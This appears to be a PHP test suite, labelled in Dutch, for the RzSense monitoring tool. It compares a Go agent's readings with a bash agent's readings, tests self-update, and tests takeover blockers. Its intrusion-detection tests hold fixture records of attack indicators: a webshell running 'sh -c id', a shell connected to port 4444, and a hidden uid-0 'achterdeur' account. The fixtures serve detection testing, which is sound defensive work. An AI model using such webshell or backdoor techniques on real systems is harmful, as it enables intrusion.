            'probe' => 'http', 'probe_rc' => 0, 'probe_msg' => 'HTTP 200 in 9 ms', 'log_errors' => 0, 'log_last' => '', 'custom_rc' => null, 'custom_msg' => ''],
        'cloudflared' => ['sub' => 'failed']],
    'svc_tests' => ['61' => ['ok' => true, 'msg' => 'HTTP 200 in 40 ms'], '62' => ['ok' => false, 'msg' => 'poort 9000 op 127.0.0.1 antwoordt niet']],
    'svc_list' => [['cron', 'active', 1], ['nginx', 'active', 1], ['sshd', 'active', 1], ['cloudflared', 'activating', 1]]];
$gsBash = AgentShadow::bashNow($gsH);
ok(count($gsBash['svc'] ?? []) === 2 && count($gsBash['svc_tests'] ?? []) === 2 && count($gsBash['svclist'] ?? []) === 4, 'dienstdetails, extra tests en de dienstenlijst van de bash-agent');
$gsCmp = array_column(AgentShadow::compare($gsCore, $gsBash), null, 'k');
ok(isset($gsCmp['dienst nginx: details'], $gsCmp['dienst cloudflared: details'], $gsCmp['extra test #61'], $gsCmp['extra test #62'], $gsCmp['diensten om uit te kiezen']) && !array_filter($gsCmp, static fn($i) => !$i['ok']),
    'gelijk: zelfde poorten (in een andere volgorde), zelfde test en uitkomst; de responstijd, het eigen testscript en één dienst die net start tellen niet');
ok(str_contains($gsCmp['dienst nginx: details']['bash'], 'poorten 80,443') && str_contains($gsCmp['dienst nginx: details']['bash'], 'http goed') && str_contains($gsCmp['dienst cloudflared: details']['go'], 'draait niet'), 'leesbaar: status, poorten en de uitkomst van de test');
$gsBad = $gsCore;
$gsBad['svc']['nginx']['ports'] = [80];                  // een poort gemist
$gsBad['svc']['cloudflared'] = ['sub' => 'running', 'type' => 'simple', 'pid' => 9, 'ports' => []];   // de een zegt mislukt, de ander draait
$gsBad['svc_tests']['61']['ok'] = false;
unset($gsBad['svc_tests']['62']);
$gsBad['svc_list'] = [['cron', 'active', 1], ['nginx', 'failed', 0], ['sshd', 'inactive', 0], ['cloudflared', 'active', 0], ['nieuw', 'active', 1]];
$gsD = array_keys(array_column(array_filter(AgentShadow::compare($gsBad, $gsBash), static fn($i) => !$i['ok']), null, 'k'));
sort($gsD);
ok($gsD === ['dienst cloudflared: details', 'dienst nginx: details', 'diensten om uit te kiezen', 'extra test #61', 'extra test #62'], 'een gemiste poort, wel of niet draaien, een andere uitkomst van een test, een niet gemeten test en een andere lijst vallen elk op');
$gsProbe = $gsCore;
$gsProbe['svc']['nginx']['probe_rc'] = 2;
ok(in_array('dienst nginx: details', array_column(array_filter(AgentShadow::compare($gsProbe, $gsBash), static fn($i) => !$i['ok']), 'k'), true), 'een test die bij de een goed is en bij de ander fout, valt op');
q('DELETE FROM hosts WHERE id = ?', [$gsH]);

section('Proef met de Go-agent: zelf bijwerken (1.343.0)');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('go-unit5', '192.0.2.81', 'agent', 1)");
$guH = (int) db()->lastInsertId();
$guCore = ['cpu' => ['pct' => 1.0, 'load' => [0, 0, 0], 'cores' => 1], 'mem' => ['total' => 1, 'avail' => 1, 'swap_total' => 0, 'swap_free' => 0]];
$guDir = SM_ROOT . '/agent-win/dist';
$guMade = [];
foreach (['rzsense-linux-arm64', 'rzsense-linux-arm64.sig'] as $guF) {   // alleen als GitHub ze nog niet gebouwd heeft: tijdelijk een testbestand
    if (!is_file("$guDir/$guF")) {
        @mkdir($guDir, 0775, true);
        file_put_contents("$guDir/$guF", 'test');
        $guMade[] = "$guDir/$guF";
    }
}
$guR = AgentShadow::receive(['id' => $guH], ['agent_version' => '0.0.1', 'arch' => 'arm64', 'core' => $guCore, 'update_last' => '2026-11-27 ✘ kan niet schrijven']);
ok(($guR['update']['version'] ?? '') === AGENT_WIN_LATEST && ($guR['update']['sha256'] ?? '') === hash_file('sha256', "$guDir/rzsense-linux-arm64"), 'een oudere Go-agent krijgt de nieuwe versie en de SHA-256 van het bestand voor zijn processor');
ok(str_contains((string) AgentShadow::get($guH)['shadow']['update_last'], 'kan niet schrijven'), 'wat de agent over het bijwerken meldt, staat in RzSense');
ok(AgentShadow::receive(['id' => $guH], ['agent_version' => AGENT_WIN_LATEST, 'arch' => 'arm64', 'core' => $guCore])['update'] === null
    && AgentShadow::receive(['id' => $guH], ['agent_version' => '99.0.0', 'arch' => 'arm64', 'core' => $guCore])['update'] === null, 'dezelfde of een nieuwere versie: niets bijwerken (nooit terug naar een oudere)');
ok(AgentShadow::receive(['id' => $guH], ['agent_version' => '0.0.1', 'arch' => 'mips', 'core' => $guCore])['update'] === null
    && AgentShadow::receive(['id' => $guH], ['agent_version' => '0.0.1', 'core' => $guCore])['update'] === null
    && AgentShadow::receive(['id' => $guH], ['agent_version' => 'raar', 'arch' => 'arm64', 'core' => $guCore])['update'] === null, 'een onbekende processor of versie: niets bijwerken');
foreach ($guMade as $guF) {
    @unlink($guF);
}
q('DELETE FROM hosts WHERE id = ?', [$guH]);

section('Proef met de Go-agent: wat een echte server liet zien (1.345.2)');
$rcC = static fn(string $issuer, string $cn = 'Root'): array => ['cn' => $cn, 'issuer' => $issuer, 'not_after' => 2000000000, 'chain_n' => 1, 'chain_min' => 2000000000, 'chain_cn' => $cn];
$rcBash = ['certs' => ['/a.0' => $rcC('Starfield Technologies\\'), '/b.0' => $rcC('NetLock Kft.', 'F\\C5\\91tan\\C3\\BAs\\C3\\ADtv\\C3\\A1ny'), '/c.0' => $rcC('Echt Anders BV')],
    'svc' => ['x' => ['sub' => 'running', 'type' => 'simple', 'pid' => 5, 'ports' => [], 'sockets' => ['/run/x.sock']]],
    'svclist' => [['a', 'active', 1], ['dbus-:1.1-org.x@11192', 'active', 0]]];
$rcGo = ['certs' => [['source' => '/a.0'] + $rcC('Starfield Technologies, Inc.'), ['source' => '/b.0'] + $rcC('NetLock Kft.', 'Főtanúsítvány'), ['source' => '/c.0'] + $rcC('Iets Anders BV')],
    'svc' => ['x' => ['sub' => 'running', 'type' => 'simple', 'pid' => 5, 'ports' => [], 'sockets' => []]],
    'svc_list' => [['a', 'active', 1], ['dbus-:1.1-org.x@11194', 'active', 0]]];
$rcI = array_column(AgentShadow::compare($rcGo, $rcBash), null, 'k');
ok($rcI['certificaat /a.0']['ok'] && $rcI['certificaat /b.0']['ok'], 'een naam die de bash-agent bij een komma afkapt of met \\C5\\91 schrijft is hetzelfde certificaat');
ok(!$rcI['certificaat /c.0']['ok'], 'een echt andere uitgever blijft een verschil');
ok(!$rcI['dienst x: details']['ok'] && str_contains($rcI['dienst x: details']['bash'], 'sockets: /run/x.sock') && str_contains($rcI['dienst x: details']['go'], 'sockets:'), 'bij een verschil in de details staat welk onderdeel verschilt: ' . $rcI['dienst x: details']['bash']);
ok($rcI['diensten om uit te kiezen']['ok'], 'een tijdelijke dienst met een ander nummer is geen verschil');
$rcMany = [];
for ($rcN = 0; $rcN < 100; $rcN++) {
    $rcMany["/m$rcN.0"] = $rcC('X');
}
$rcGoMany = array_map(static fn($k) => ['source' => $k] + $rcC('X'), [...array_keys($rcMany), '/extra1.0', '/extra2.0']);
ok(array_column(AgentShadow::compare(['certs' => $rcGoMany], ['certs' => $rcMany]), null, 'k')['certificaten: lijst']['ok'], 'bij 100 of meer certificaten (de grens van RzSense) telt wat de Go-agent meer heeft niet als verschil');

section('Overnemen per server door de Go-agent (1.344.0)');
$tkOld = [];
foreach (['auth_events', 'weblog_swag', 'weblog_ha', 'weblog_vw', 'patch_on', 'ids_enabled', 'vuln_enabled', 'agent_tick'] as $tkK) {
    $tkOld[$tkK] = setting($tkK);
}
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('go-take', '192.0.2.80', 'agent', 1)");
$tkH = (int) db()->lastInsertId();
$tkHost = static fn() => q('SELECT * FROM hosts WHERE id = ?', [$tkH])->fetch();
// 1.369.1: de nieuwste Go-agent is wat er echt gebouwd klaarstaat (agent-win/dist/VERSION), niet het nummer in de code
$awRoot = sys_get_temp_dir() . '/rz-awb-' . getmypid();
@mkdir("$awRoot/agent-win/dist", 0700, true);
file_put_contents("$awRoot/agent-win/VERSION", "0.37.0\n");
$awNoDist = agent_win_built($awRoot);
file_put_contents("$awRoot/agent-win/dist/VERSION", "0.36.5\n");
$awOld = agent_win_built($awRoot);
file_put_contents("$awRoot/agent-win/dist/VERSION", "0.37.0\n");
$awSame = agent_win_built($awRoot);
file_put_contents("$awRoot/agent-win/dist/VERSION", "rommel\n");
$awBad = agent_win_built($awRoot);
@unlink("$awRoot/agent-win/dist/VERSION"); @unlink("$awRoot/agent-win/VERSION"); @rmdir("$awRoot/agent-win/dist"); @rmdir("$awRoot/agent-win"); @rmdir($awRoot);
ok($awNoDist === '0.37.0' && $awOld === '0.36.5' && $awSame === '0.37.0' && $awBad === '0.37.0',
    "nieuwste Go-agent: wat er gebouwd is ($awNoDist $awOld $awSame $awBad)");
ok(agent_latest('linux-go') === AGENT_WIN_LATEST && agent_latest('linux') === AGENT_LATEST && agent_latest(null) === AGENT_LATEST, 'een server waar de Go-agent het werk doet, wordt vergeleken met de nieuwste Go-agent');
ok(AgentCrypto::capVersion('0.13.0', 'linux-go') === AgentCrypto::PINURL_MIN && AgentCrypto::capVersion('1.120.0', 'linux') === '1.120.0' && AgentCrypto::capVersion(null, 'linux-go') === null,
    'de Go-agent op Linux krijgt de eigen sleutel en de controle per adres');
save_setting('auth_events', '1');
save_setting('patch_on', '1');
$tkB = AgentTakeover::blockers($tkHost());
ok(!in_array('Updates', $tkB, true) && !in_array('Logins, sudo en su', $tkB, true), 'logins (1.345.0) en updates (1.346.0) houden het overnemen niet meer tegen: ' . implode(', ', $tkB));
$tkK2 = array_column(AgentShadow::compare(['time' => ['src' => 'chrony', 'sync' => true, 'offset_ms' => 0.4], 'packages' => ['mgr' => 'rpm', 'os' => ['id' => 'Rocky', 'version' => '9.5'], 'kernel' => ['running' => '5.14.0-503', 'latest' => '5.14.0-503'],
        'exposed' => [['openssh-server', 22, 'tcp']], 'list' => [['bash', '5.1.8', 'x86_64', 'bash', '5.1.8'], ['openssl', '3.2.2', 'x86_64', 'openssl', '3.2.2']]]],
    ['time' => ['src' => 'chrony', 'sync' => true, 'offset_ms' => -0.2], 'inventory' => ['mgr' => 'rpm', 'os_id' => 'rocky', 'os_version' => '9.5', 'kernel_running' => '5.14.0-503', 'kernel_latest' => '5.14.0-503',
        'exposed' => [['openssh-server', 22, 'tcp']], 'list' => [['openssl', '3.2.2', 'x86_64', 'openssl', '3.2.2'], ['bash', '5.1.8', 'x86_64', 'bash', '5.1.8'], ['zlib', '1.2', 'x86_64', 'zlib', '1.2']]]]), null, 'k');
ok($tkK2['klok']['ok'] && $tkK2['software: systeem']['ok'] && $tkK2['software: bereikbaar via het netwerk']['ok'], 'proef: klok, systeem en bereikbare pakketten gelijk');
ok(!$tkK2['software: pakketten']['ok'] && str_contains($tkK2['software: pakketten']['bash'], 'zlib'), 'proef: een pakket dat de Go-agent mist is een verschil: ' . $tkK2['software: pakketten']['bash']);
$tkSm = ['dev' => '/dev/sda', 'model' => 'SSD 870', 'passed' => true, 'temp' => 29, 'wear' => 3, 'realloc' => 0, 'pending' => 0, 'media_err' => null];
$tkPa = ['at' => time(), 'tool' => 'mtr', 'dev' => 'eth0', 'src' => '192.168.2.20', 'gw' => '192.168.2.1', 'speed' => 1000, 'virt' => 'kvm', 'hops' => [['n' => 1], ['n' => 2]], 'via' => [], 'ping' => ['ip' => '192.0.2.9', 'loss' => 0.0]];
$tkH3 = array_column(AgentShadow::compare(['smart' => [['temp' => 31] + $tkSm, ['dev' => '/dev/sdb', 'standby' => true]], 'ups' => [['name' => 'apc', 'status' => 'OL', 'charge' => 98, 'model' => 'Back-UPS']],
        'path' => ['31' => ['hops' => [['n' => 1], ['n' => 2], ['n' => 3]]] + $tkPa, '32' => ['gw' => '192.168.2.254'] + $tkPa]],
    ['smart' => [$tkSm, ['dev' => '/dev/sdb', 'model' => 'HDD', 'passed' => true, 'temp' => 30]], 'ups' => [['name' => 'apc', 'status' => 'OL', 'charge' => 97, 'model' => 'Back-UPS']], 'path' => ['31' => $tkPa, '32' => $tkPa]]), null, 'k');
ok($tkH3['schijf /dev/sda: gezondheid']['ok'] && $tkH3['schijf /dev/sdb: gezondheid']['ok'] && $tkH3['UPS apc']['ok'], 'proef: schijfgezondheid (2 graden verschil, een schijf in slaapstand) en UPS gelijk');
ok($tkH3['pad-check #31']['ok'] && !$tkH3['pad-check #32']['ok'], 'proef: een hop meer is hetzelfde pad, een andere gateway niet');
$tkMq = array_column(AgentShadow::compare(['mailq' => [['name' => 'postfix', 'n' => 12, 'deferred' => 2, 'oldest' => 90], ['name' => 'axigen', 'n' => 3, 'oldest' => 50]]],
    ['mailq' => [['name' => 'postfix', 'n' => 14, 'deferred' => 2, 'oldest' => 95], ['name' => 'axigen', 'n' => null, 'err' => 'noaccess']]]), null, 'k');
ok($tkMq['Mailwachtrij postfix']['ok'] && !$tkMq['Mailwachtrij axigen']['ok'], 'proef: mailwachtrij met een paar mails verschil gelijk, geen toegang (Axigen) een verschil');
ok(!array_column(AgentShadow::compare(['smart' => [['passed' => false] + $tkSm]], ['smart' => [$tkSm]]), null, 'k')['schijf /dev/sda: gezondheid']['ok'], 'proef: een andere uitkomst van de zelftest is een verschil');
$tkPv = array_column(AgentShadow::compare(['pve' => ['qemu' => [['vmid' => 100, 'name' => 'web', 'status' => 'running'], ['vmid' => 101, 'name' => 'db', 'status' => 'running']], 'lxc' => [['vmid' => '200', 'name' => 'dns', 'status' => 'running']],
        'conf' => [['qemu', 100, 1, 1, 0]], 'storage' => [['storage' => 'pbs'], ['storage' => 'local']]], 'truenas' => ['version' => "25.04.1\n", 'apps' => [['name' => 'jellyfin', 'state' => 'running']]]],
    ['pveg' => ['100' => ['kind' => 'vm', 'name' => 'web', 'status' => 'running', 'onboot' => 1, 'agent' => 1], '101' => ['kind' => 'vm', 'name' => 'db', 'status' => 'stopped'], '200' => ['kind' => 'ct', 'name' => 'dns', 'status' => 'running']],
        'pves' => ['local' => [], 'pbs' => []], 'truenas' => ['v' => '25.04.1', 'apps' => [['n' => 'jellyfin', 'st' => 'RUNNING']]]]), null, 'k');
ok($tkPv['Proxmox: guests']['ok'] && $tkPv['Proxmox-guest 100']['ok'] && !$tkPv['Proxmox-guest 101']['ok'] && $tkPv['Proxmox-guest 200']['ok'] && $tkPv['Proxmox: opslag']['ok'] && $tkPv['TrueNAS']['ok'],
    'proef: Proxmox-guests per VMID (een andere status is een verschil), de opslag en TrueNAS (versie en apps) vergeleken');
q("INSERT INTO checks (host_id, name, type, target, enabled) VALUES (?, 'pve', 'pve', 'guests', 1), (?, 'tn', 'truenas', '', 1)", [$tkH, $tkH]);
ok(!preg_match('/pve|truenas/', implode(' ', AgentTakeover::blockers($tkHost()))), 'checks op Proxmox en TrueNAS houden het overnemen niet meer tegen (1.354.0): ' . implode(', ', AgentTakeover::blockers($tkHost())));
q("DELETE FROM checks WHERE host_id = ? AND type IN ('pve', 'truenas')", [$tkH]);
// 1.394.1: op TrueNAS SCALE nog niet overnemen (eigen server, want Truenas::is onthoudt het per server)
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('go-take-tn', '192.0.2.81', 'agent', 1)");
$tkTn = (int) db()->lastInsertId();
AgentData::put($tkTn, 'cfg', ['sched' => 'truenas']);
$tkTnB = AgentTakeover::blockers(q('SELECT * FROM hosts WHERE id = ?', [$tkTn])->fetch());
ok(in_array(t('TrueNAS SCALE (de Go-agent wordt hier nog niet ondersteund)'), $tkTnB, true) && !in_array(t('TrueNAS SCALE (de Go-agent wordt hier nog niet ondersteund)'), AgentTakeover::blockers($tkHost()), true),
    'de Go-agent neemt het werk niet over op TrueNAS SCALE (1.394.1), wel op een gewone server: ' . implode(', ', $tkTnB));
q('DELETE FROM agent_data WHERE host_id = ?', [$tkTn]);
q('DELETE FROM hosts WHERE id = ?', [$tkTn]);
$tkWg = static fn(array $go) => array_column(AgentShadow::compare(['wg' => $go], ['wg' => [['id' => 'wg0:AbCd', 'endpoint' => '203.0.113.7:51820', 'hs' => 30, 'rx' => 1], ['id' => 'wg0:Zz99', 'endpoint' => '', 'hs' => -1]]]), null, 'k')['WireGuard: peers']['ok'];
ok($tkWg([['id' => 'wg0:Zz99', 'endpoint' => '', 'hs' => -1], ['id' => 'wg0:AbCd', 'endpoint' => '203.0.113.7:51820', 'hs' => 95, 'rx' => 999]]) && !$tkWg([['id' => 'wg0:AbCd', 'endpoint' => '198.51.100.1:51820', 'hs' => 30]]),
    'proef: WireGuard-peers gelijk (handshake en verkeer lopen door en tellen niet); een ander endpoint of een peer minder is een verschil');
q("INSERT INTO checks (host_id, name, type, target, enabled) VALUES (?, 'db', 'mysql', 'localhost', 1), (?, 'vpn', 'vpn', 'wg0:AbCd', 1), (?, 'verkeer', 'traffic', '', 1)", [$tkH, $tkH, $tkH]);
ok(!preg_match('/mysql|vpn|traffic|Databasechecks/', implode(' ', AgentTakeover::blockers($tkHost()))), 'checks op een database, VPN en netwerkverkeer houden het overnemen niet meer tegen (1.355.0): ' . implode(', ', AgentTakeover::blockers($tkHost())));
q("DELETE FROM checks WHERE host_id = ? AND type IN ('mysql', 'vpn', 'traffic')", [$tkH]);
q('UPDATE hosts SET certscan_req = 5 WHERE id = ?', [$tkH]);
AgentData::put($tkH, 'selftest_req', ['id' => 123, 'at' => time()]);
$tkLines = agent_tests_text($tkH, true);
ok(!preg_match('/selftest|certscan|“/u', implode(' ', AgentTakeover::blockers($tkHost()))), 'Opnieuw zoeken naar certificaten en 🧪 Test houden het overnemen niet tegen (1.356.0): ' . implode(', ', AgentTakeover::blockers($tkHost())) . ' | ' . str_replace(["\t", "\n"], [' ', ' / '], $tkLines));
q('UPDATE hosts SET certscan_req = 0 WHERE id = ?', [$tkH]);
AgentData::put($tkH, 'selftest_req', null);
$tkSv = static fn(array $go) => array_column(AgentShadow::compare(['svc' => ['x' => $go + ['sub' => 'running', 'type' => 'simple', 'ports' => []]]],
    ['svc' => ['x' => ['sub' => 'running', 'type' => 'simple', 'pid' => 10, 'since' => 1000, 'ports' => []]]]), null, 'k')['dienst x: details']['ok'];
ok($tkSv(['pid' => 10, 'since' => 1005]) && !$tkSv(['pid' => 10, 'since' => 1100]), 'proef: "sinds" mag een paar seconden schelen (de klok is na het opstarten gelijkgezet), geen minuten');
ok($tkSv(['pid' => 77, 'since' => 5000]) && !$tkSv(['pid' => 77, 'since' => 1000]), 'proef: een dienst die opnieuw gestart is sinds de meting van de bash-agent is geen verschil; een ander hoofdproces zonder herstart wel');
$tkIb = ['files' => ['/etc/passwd' => str_repeat('a', 64), '/etc/shadow' => str_repeat('b', 64), '/etc/hosts' => 'geen-hash'], 'users' => [['root', 0], ['piet', 1000]], 'groups' => ['wheel' => ['piet', 'jan']],
    'modules' => ['ext4', 'nf_tables'], 'procs' => [['pid' => 5, 'exe' => '/tmp/x', 'user' => 'piet', 'cmd' => 'geheim --token abc']], 'units' => ['sshd.service', 'cron.service']];
AgentShadow::noteBashIds($tkH, $tkIb);
ok(AgentData::get($tkH, 'ids_obs_bash') === null, 'zonder lopende proef bewaart RzSense niets van het IDS voor de vergelijking');
AgentData::put($tkH, 'shadow', ['at' => now(), 'rounds' => 1, 'rounds_ok' => 1, 'win' => '1']);
AgentShadow::noteBashIds($tkH, $tkIb);
$tkIs = AgentData::get($tkH, 'ids_obs_bash');
ok(count($tkIs['files']) === 2 && !isset($tkIs['procs'][0]['cmd']) && $tkIs['procs'][0]['exe'] === '/tmp/x', 'bewaard voor de proef: alleen geldige SHA-256\'s, en van processen niet de opdrachtregel');
AgentShadow::noteBashIds($tkH, ['units' => null] + $tkIb);
ok(AgentData::get($tkH, 'ids_obs_bash')['units'] === ['sshd.service', 'cron.service'], 'de lijst met diensten (eens per 10 minuten) blijft bewaard tot de volgende');
$tkIg = ['files' => ['/etc/passwd' => str_repeat('a', 64), '/etc/shadow' => str_repeat('b', 64)], 'users' => [['piet', 1000], ['root', 0]], 'groups' => ['wheel' => ['jan', 'piet']],
    'modules' => ['nf_tables', 'ext4'], 'procs' => [['pid' => 5, 'exe' => '/tmp/x']], 'units' => ['cron.service', 'sshd.service']];
$tkIc = static fn(array $go) => array_column(AgentShadow::compare(['ids_obs' => $go], ['ids_obs' => $tkIs]), 'ok', 'k');
ok(!in_array(false, $tkIc($tkIg), true) && count($tkIc($tkIg)) === 6, 'IDS-proef: dezelfde waarneming (andere volgorde) is gelijk: ' . json_encode($tkIc($tkIg), JSON_UNESCAPED_UNICODE));
$tkId = $tkIc(['users' => [['root', 0], ['piet', 1000], ['achterdeur', 0]], 'files' => ['/etc/passwd' => str_repeat('a', 64)]] + $tkIg);
ok(!$tkId['IDS (proef): gebruikers'] && !$tkId['IDS (proef): gevoelige bestanden'] && $tkId['IDS (proef): kernelmodules'], 'IDS-proef: een gebruiker meer of een bestand minder is een verschil');
// 1.359.0: het tweede deel van het waarnemen
$tkI2 = ['web' => [['pid' => 9, 'start' => 1, 'user' => 'www-data', 'tool' => 'sh', 'web' => 'php-fpm8.2', 'cmd' => 'sh -c id']], 'conns' => [['kind' => 'shell', 'proc' => 'bash', 'pid' => 4, 'local' => '10.0.0.1:5', 'peer' => '198.51.100.3:4444']],
    'out' => [['curl', '203.0.113.7', 443], ['php', '203.0.113.8', 80]], 'hard' => ['firewall' => 'firewalld', 'sudo_nopw' => 'piet,jan', 'ssh_root' => 'no'], 'suid' => ['/usr/bin/su', '/usr/bin/sudo'],
    'pkgdiff' => [], 'fimc' => ['/opt', '/etc/nginx'], 'fim' => ['n' => 3]];
AgentShadow::noteBashIds($tkH, $tkI2 + $tkIb);
AgentShadow::noteBashIds($tkH, ['hard' => null, 'suid' => null] + $tkI2 + $tkIb);
$tkIs2 = AgentData::get($tkH, 'ids_obs_bash');
ok($tkIs2['hard']['firewall'] === 'firewalld' && $tkIs2['suid'] === null && $tkIs2['web'] === [['sh', 'php-fpm8.2', 'www-data']], 'bewaard voor de proef: hardening (eens per uur) blijft staan, van een webshell niet de opdrachtregel');
$tkIg2 = ['web' => [['pid' => 12, 'start' => 7, 'user' => 'www-data', 'tool' => 'sh', 'web' => 'php-fpm8.2', 'cmd' => 'x']], 'conns' => [['kind' => 'shell', 'proc' => 'bash', 'pid' => 4, 'local' => 'x', 'peer' => '198.51.100.3:4444']],
    'out' => [['php', '203.0.113.8', 80], ['curl', '203.0.113.7', 443]], 'hard' => ['firewall' => 'firewalld', 'sudo_nopw' => 'jan,piet', 'ssh_root' => 'no', 'uid0' => ''], 'suid' => ['/usr/bin/sudo', '/usr/bin/su'],
    'pkgdiff' => [], 'fimc' => ['/etc/nginx', '/opt'], 'fim' => ['n' => 3, 'sample' => ['/etc/a' => 'h1|1|644|root:root', '/etc/b' => 'h2|2|600|root:root']]] + $tkIg;
$tkIc2 = static fn(array $go, array $extra = []) => array_column(AgentShadow::compare(['ids_obs' => $go], ['ids_obs' => $extra + ['suid' => ['/usr/bin/su', '/usr/bin/sudo'], 'pkgdiff' => []] + $tkIs2]), 'ok', 'k');
$tkBase = ['fim_base' => ['/etc/a' => 'h1|1|644|root:root', '/etc/b' => 'h2|2|600|root:root'], 'fim_count' => 3];
$tkR2 = $tkIc2($tkIg2, $tkBase);
ok(!in_array(false, $tkR2, true) && count($tkR2) === 14, 'IDS-proef, tweede deel: dezelfde waarneming is gelijk (een instelling die alleen de Go-agent stuurt telt niet): ' . json_encode($tkR2, JSON_UNESCAPED_UNICODE));
ok($tkIc2(['hard' => ['ww_files' => '/etc/b,/etc/c'] + $tkIg2['hard']] + $tkIg2, ['hard' => ['ww_files' => '/etc/a,/etc/b'] + $tkIs2['hard']] + $tkBase)['IDS (proef): hardening']
    && !$tkIc2(['hard' => ['ww_files' => ''] + $tkIg2['hard']] + $tkIg2, ['hard' => ['ww_files' => '/etc/a'] + $tkIs2['hard']] + $tkBase)['IDS (proef): hardening'],
    'IDS-proef: bij bestanden die iedereen mag wijzigen telt óf ze er zijn, niet welke vijf voorbeelden meegingen');
$tkR3 = $tkIc2(['hard' => ['firewall' => 'none'] + $tkIg2['hard'], 'suid' => ['/usr/bin/su', '/tmp/a', '/tmp/b'], 'fimc' => ['/opt'],
    'fim' => ['n' => 9, 'sample' => ['/etc/a' => 'h1|1|644|root:root', '/etc/b' => 'anders|2|600|root:root']]] + $tkIg2, $tkBase);
ok(!$tkR3['IDS (proef): hardening'] && !$tkR3['IDS (proef): SUID-bestanden'] && !$tkR3['IDS (proef): mappen om te bewaken'] && !$tkR3['IDS (proef): bestanden bewaken'] && $tkR3['IDS (proef): webshells'],
    'IDS-proef, tweede deel: een andere firewall, twee SUID-bestanden meer, een map minder of een ander aantal bewaakte bestanden is een verschil');
ok(!isset($tkIc2($tkIg2)['IDS (proef): bestanden bewaken']), 'IDS-proef: zonder basismeting in RzSense worden bewaakte bestanden niet vergeleken');
AgentData::put($tkH, 'shadow', null);
AgentData::put($tkH, 'ids_obs_bash', null);
$tkCt = ['name' => 'web', 'user' => 'root', 'pod' => '', 'image' => 'nginx:1.27', 'state' => 'running', 'health' => 'healthy', 'exit_code' => 0, 'restarts' => 2];
$tkC4 = array_column(AgentShadow::compare(['podman' => ['containers' => [$tkCt, ['name' => 'db', 'user' => 'piet', 'state' => 'exited'] + $tkCt, ['name' => 'extra'] + $tkCt]]],
    ['containers' => ['web' => $tkCt, 'piet/db' => ['name' => 'db', 'user' => 'piet', 'state' => 'running'] + $tkCt]]), null, 'k');
ok(!$tkC4['containers: lijst']['ok'] && str_contains($tkC4['containers: lijst']['go'], 'extra') && $tkC4['container web']['ok'] && !$tkC4['container piet/db']['ok'],
    'proef: containers per naam vergeleken (rootless als gebruiker/naam); een andere status of een extra container is een verschil');
q("INSERT INTO checks (host_id, name, type, target, heal, enabled) VALUES (?, 'sshd', 'service', 'sshd', 'restart', 1)", [$tkH]);
ok(str_contains(agent_tests_text($tkH, true), "\theal\tsvc\tsshd") && !preg_match('/herstellen|“heal”/u', implode(' ', AgentTakeover::blockers($tkHost()))), 'zelf herstellen staat in de testlijst en houdt het overnemen niet meer tegen (1.352.0)');
q('UPDATE hosts SET watchdog = 1 WHERE id = ?', [$tkH]);
ok(str_contains(agent_tests_text($tkH, true), "\twatchdog\t") && !in_array('De waakhond', AgentTakeover::blockers($tkHost()), true), 'de waakhond staat in de testlijst en houdt het overnemen niet meer tegen (1.353.0)');
q('UPDATE hosts SET watchdog = 0 WHERE id = ?', [$tkH]);
q("DELETE FROM checks WHERE host_id = ? AND name = 'sshd'", [$tkH]);
q("INSERT INTO checks (host_id, name, type, target, enabled) VALUES (?, 'ctr', 'container', 'web', 1), (?, 'pm', 'podman', '', 1), (?, 'hb', 'heartbeat', 'backup', 1)", [$tkH, $tkH, $tkH]);
ok(!preg_match('/container|podman|heartbeat/', implode(' ', AgentTakeover::blockers($tkHost()))), 'checks op containers, Podman en heartbeats houden het overnemen niet meer tegen (1.351.0): ' . implode(', ', AgentTakeover::blockers($tkHost())));
q("DELETE FROM checks WHERE host_id = ? AND type IN ('container', 'podman', 'heartbeat')", [$tkH]);
q("INSERT INTO checks (host_id, name, type, target, enabled) VALUES (?, 'schijven', 'smart', '', 1), (?, 'ups', 'ups', '', 1), (?, 'pad', 'path', '192.0.2.9', 1)", [$tkH, $tkH, $tkH]);
ok(!preg_match('/smart|ups|path|Pad-checks/', implode(' ', AgentTakeover::blockers($tkHost()))), 'checks op schijfgezondheid, UPS en een pad houden het overnemen niet meer tegen (1.348.0): ' . implode(', ', AgentTakeover::blockers($tkHost())));
q("DELETE FROM checks WHERE host_id = ? AND type IN ('smart', 'ups', 'path')", [$tkH]);
q("INSERT INTO checks (host_id, name, type, target, command, enabled) VALUES (?, 'uptime', 'command', '', ?, 1)", [$tkH, json_encode(['cmd' => 'uptime', 'timeout' => 5])]);
$tkCmdOld = [setting('agent_commands')];
save_setting('agent_commands', 'nobody');
ok(str_contains(agent_tests_text($tkH, true), "\tcmd\t") && !preg_match('/command|Commando/', implode(' ', AgentTakeover::blockers($tkHost()))), 'een commando-check staat in de testlijst en houdt het overnemen niet meer tegen (1.349.0)');
q("INSERT INTO checks (host_id, name, type, target, options, enabled) VALUES (?, 'fouten', 'log', '/var/log/syslog', ?, 1)", [$tkH, json_encode(['pattern' => 'error'])]);
q("INSERT INTO log_sources (host_id, name, kind, spec, level) VALUES (?, 'syslog', 'file', '/var/log/syslog', 0)", [$tkH]);
ok(str_contains(agent_tests_text($tkH, true), "\tlogsrc\t") && str_contains(agent_tests_text($tkH, true), "\tlog\t") && !preg_match('/Logs verzamelen|“log”/u', implode(' ', AgentTakeover::blockers($tkHost()))),
    'een log-check en een logbron staan in de testlijst en houden het overnemen niet meer tegen (1.350.0): ' . implode(', ', AgentTakeover::blockers($tkHost())));
q("DELETE FROM checks WHERE host_id = ? AND type = 'log'", [$tkH]);
q('DELETE FROM log_sources WHERE host_id = ?', [$tkH]);
$tkCmdOld[0] === null ? q("DELETE FROM settings WHERE name = 'agent_commands'") : save_setting('agent_commands', (string) $tkCmdOld[0]);
unset($GLOBALS['rz_settings']);
q("DELETE FROM checks WHERE host_id = ? AND type = 'command'", [$tkH]);
save_setting('vuln_enabled', '1');
ok(!in_array('Kwetsbaarheden (de softwarelijst van deze server)', AgentTakeover::blockers($tkHost()), true), 'Kwetsbaarheden houdt het overnemen niet meer tegen (1.347.0)');
ok(Patch::agentOk(['os' => 'linux-go', 'agent_version' => '0.15.0', 'id' => $tkH]) && !Patch::agentOk(['os' => 'linux', 'agent_version' => '1.50.0', 'id' => $tkH]), 'de Go-agent die het werk doet kan updates; een oude bash-agent niet');
